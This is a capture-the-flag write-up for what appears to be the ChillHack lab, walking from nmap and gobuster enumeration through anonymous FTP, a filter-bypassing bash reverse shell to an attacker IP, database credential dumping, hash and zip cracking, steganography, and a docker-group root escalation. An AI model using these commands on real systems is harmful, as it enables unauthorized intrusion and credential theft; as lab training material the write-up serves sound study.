# ChillHack-writeup

nmap: found open ftp with anonymous login allowed; http and ssh were open as well.

```bash
(base) raphaelybsk@Raphaels-MacBook-Air-3 ~ % nmap -A 10.129.163.62
Starting Nmap 7.991 ( [https://nmap.org](https://nmap.org/) ) at 2026-09-29 21:15 +0100
Nmap scan report for 10.129.163.62
Host is up (0.042s latency).
Not shown: 997 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to ::ffff:192.168.132.179
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.5 - secure, fast, stable
|*End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|*-rw-r--r--    1 1001     1001           90 Oct 03  2020 note.txt
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 2f:78:49:7a:a8:1c:f3:47:02:0f:67:66:d5:2c:22:c6 (RSA)
|   256 fc:ad:d9:99:57:a2:ed:7b:4b:e6:e1:84:ce:66:8f:53 (ECDSA)
|_  256 41:65:33:89:ed:d3:d6:70:c3:51:11:90:ad:c3:81:75 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Game Info
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
Service detection performed. Please report any incorrect results at [https://nmap.org/submit/](https://nmap.org/submit/) .
Nmap done: 1 IP address (1 host up) scanned in 21.01 seconds
```

Found a .txt file with anonymous login in ftp with possible usernames (Anurodh and Apaar)

```bash
(base) raphaelybsk@Raphaels-MacBook-Air-3 ~ % ftp 10.129.163.62    
Connected to 10.129.163.62.
220 (vsFTPd 3.0.5)
Name (10.129.163.62:raphaelybsk): anonymous
331 Please specify the password.
Password: 
230 Login successful.
ftp> ls
200 PORT command successful. Consider using PASV.
150 Here comes the directory listing.
-rw-r--r--    1 1001     1001           90 Oct 03  2020 note.txt
226 Directory send OK.

(base) raphaelybsk@Raphaels-MacBook-Air-3 ~ % cat note.txt 
Anurodh told me that there is some filtering on strings being put in the command -- Apaar 
```

Found subfolder /secret with gobuster, where it was given a simple command line where I could execute a few commands like `whoami`, `id` and `/bin/sh`.

```bash
(base) raphaelybsk@Raphaels-MacBook-Air-3 ~ % gobuster dir -u http://10.129.163.62/ -w SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt

# Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)

# [+] Url: http://10.129.163.62/
[+] Method: GET
[+] Threads: 10
[+] Wordlist: SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
[+] Negative Status codes: 404
[+] User Agent: gobuster/3.8.2
[+] Timeout: 10s

# Starting gobuster in directory enumeration mode

# images (Status: 301) [Size: 315] [--> http://10.129.163.62/images/]
css (Status: 301) [Size: 312] [--> http://10.129.163.62/css/]
js (Status: 301) [Size: 311] [--> http://10.129.163.62/js/]
fonts (Status: 301) [Size: 314] [--> http://10.129.163.62/fonts/]
secret (Status: 301) [Size: 315] [--> http://10.129.163.62/secret/]
server-status (Status: 403) [Size: 278]
Progress: 220557 / 220557 (100.00%)

# Finished
```

Got the reverse shell:

```bash
/bin/b''ash -c 'b''ash -i >& /dev/tcp/192.168.132.179/4444 0>&1'
```

```bash
$ cd /var/www/files
$ cat index.php
```

On index.php, found an user and a password for MySQL: root, !@m+her00+@db.

```bash
mysql> SHOW tables;
users
mysql> SELECT * FROM users;
+----+-----------+----------+-----------+----------------------------------+
| id | firstname | lastname | username  | password                         |
+----+-----------+----------+-----------+----------------------------------+
|  1 | Anurodh   | Acharya  | Aurick    | 7e53614ced3640d5de23f111806cc4fd |
|  2 | Apaar     | Dahal    | cullapaar | 686216240e5af30df0501e53c789a649 |
+----+-----------+----------+-----------+----------------------------------+
2 rows in set (0.00 sec)
```

Cracked md5 hashes with http://crackstation.net

Anurodh: masterpassword
Apaar: dontaskdonttell

Then, found `var/www/files/images/` with suspicious files like 002d7e638fb463fb7a266f5ffc7ac47d.gif and hacker-with-laptop_23-2147985341.jpg.

Running steghide on docker:

```bash
docker run --rm -it -v $(pwd):/data -w /data ubuntu:22.04 bash 
apt-get update 
apt-get install -y steghide 
steghide extract -sf hacker-with-laptop_23-2147985341.jpg
```

Found a backup.zip, protected with a password. Cracked it with:

```bash
brew install fcrackzip
fcrackzip -u -D -p /Users/raphaelybsk/SecLists/Passwords/Leaked-Databases/rockyou.txt backup.zip
```

And then found the file source_code.php with Anurodh’s encrypted password (Base64): IWQwbnRLbjB3bVlwQHNzdzByZA==                                                                                      Decrypted it with CyberChef: !d0ntKn0wmYp@ssw0rd

Anurodh belonged to docker group, so escalated privilege with:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```